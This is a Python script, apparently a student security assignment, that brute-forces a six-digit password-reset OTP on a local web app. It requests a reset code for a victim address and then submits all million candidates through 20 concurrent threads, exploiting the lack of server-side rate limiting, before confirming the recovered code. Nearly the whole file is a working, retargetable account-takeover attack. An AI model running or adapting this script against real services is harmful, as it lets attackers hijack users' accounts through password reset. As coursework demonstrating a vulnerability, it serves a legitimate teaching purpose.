"""
Part B(ii) — OTP Brute-Force Script (Threaded / Fast Version)
CSF Assignment — Kinley Tenzin Yonten

Uses a thread pool so multiple guesses are in-flight simultaneously,
dramatically reducing wall-clock time vs. single-threaded approach.
The core logic and vulnerability being exploited are identical.
"""

import requests
import time
import threading
from concurrent.futures import ThreadPoolExecutor, as_completed

# ── Configuration ─────────────────────────────────────────────────────────────
TARGET_URL  = "http://127.0.0.1:5000/verify-otp"
FORGOT_URL  = "http://127.0.0.1:5000/forgot-otp"
EMAIL       = "victim@example.com"
THREADS     = 20     # concurrent workers — possible because no server-side limit
TIMEOUT     = 5      # seconds per request

# Shared state across threads
found_event = threading.Event()    # signals all threads to stop when OTP found
found_otp   = [None]               # mutable container to store the result
lock        = threading.Lock()
attempts    = [0]                  # shared counter

# ── Step 1: Request a fresh OTP ───────────────────────────────────────────────
print("[*] Requesting a fresh OTP from the server ...")
r = requests.post(FORGOT_URL, data={"email": EMAIL}, timeout=TIMEOUT)
print(f"    Server: {r.status_code} — {r.text.strip()[:80]}")
print("[*] Check server console for the actual OTP (ground-truth for verification).")
print()

# ── Step 2: Worker function ───────────────────────────────────────────────────
# Thread-local sessions so each thread reuses its own HTTP connection
_local = threading.local()

def get_session():
    if not hasattr(_local, "session"):
        _local.session = requests.Session()   # one persistent connection per thread
    return _local.session

def try_otp(candidate: int) -> str | None:
    """POST one candidate OTP; return the OTP string if correct, else None."""
    if found_event.is_set():       # another thread already found it — bail out
        return None

    otp_str = f"{candidate:06d}"   # zero-pad to 6 digits

    try:
        resp = get_session().post(
            TARGET_URL,
            data={"email": EMAIL, "otp": otp_str},
            timeout=TIMEOUT,
        )
    except requests.RequestException:
        return None                # network error — skip this candidate

    with lock:
        attempts[0] += 1
        # Progress every 5 000 attempts
        if attempts[0] % 5_000 == 0:
            print(f"    Tried {attempts[0]:>7,} candidates ...")

    if resp.status_code == 200 and "password reset allowed" in resp.text:
        found_event.set()          # signal all other threads to stop
        return otp_str
    return None

# ── Step 3: Launch thread pool ────────────────────────────────────────────────
print(f"[*] Launching brute-force with {THREADS} threads (000000 -> 999999) ...")
print("-" * 56)
start = time.time()

with ThreadPoolExecutor(max_workers=THREADS) as pool:
    futures = {pool.submit(try_otp, c): c for c in range(1_000_000)}

    for future in as_completed(futures):
        result = future.result()
        if result is not None:
            found_otp[0] = result
            break    # found — exit the as_completed loop; pool cleans up

# ── Step 4: Results ───────────────────────────────────────────────────────────
elapsed = time.time() - start
print("-" * 56)

if found_otp[0]:
    print(f"[+] SUCCESS!")
    print(f"    Recovered OTP  : {found_otp[0]}")
    print(f"    Attempts made  : {attempts[0]:,}")
    print(f"    Elapsed time   : {elapsed:.2f} seconds")
    print(f"    Average rate   : {attempts[0] / elapsed:,.0f} requests/second")
    print()
    # Confirm the OTP still works
    confirm = requests.post(
        TARGET_URL,
        data={"email": EMAIL, "otp": found_otp[0]},
        timeout=TIMEOUT,
    )
    print(f"[+] Final confirmation — HTTP {confirm.status_code}: {confirm.text.strip()}")
else:
    print("[-] OTP not found.")
    print(f"    Elapsed: {elapsed:.2f}s  |  Attempts: {attempts[0]:,}")
